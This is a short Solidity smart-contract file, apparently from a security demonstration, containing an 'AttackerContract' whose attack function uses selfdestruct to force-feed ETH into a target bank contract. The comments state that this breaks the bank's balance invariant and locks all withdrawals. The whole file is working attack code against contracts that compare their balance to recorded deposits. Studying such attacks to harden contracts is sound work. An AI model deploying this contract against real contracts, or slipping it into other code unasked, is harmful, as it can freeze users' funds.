// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;
/**
 * @title AttackerContract
 * @dev Contract to demonstrate the force-feeding attack
 */
contract AttackerContract {
    
    /**
     * @dev Attack function that force-feeds ETH to the vulnerable bank
     * This breaks the bank's balance invariant and locks all withdrawals
     */
    function attack(address bankAddress) external payable {
        require(msg.value > 0, "Need ETH to attack");
        
        // Force-feed ETH to the bank using selfdestruct
        // This adds ETH to the bank's balance without updating totalDeposits
        selfdestruct(payable(bankAddress));
    }
}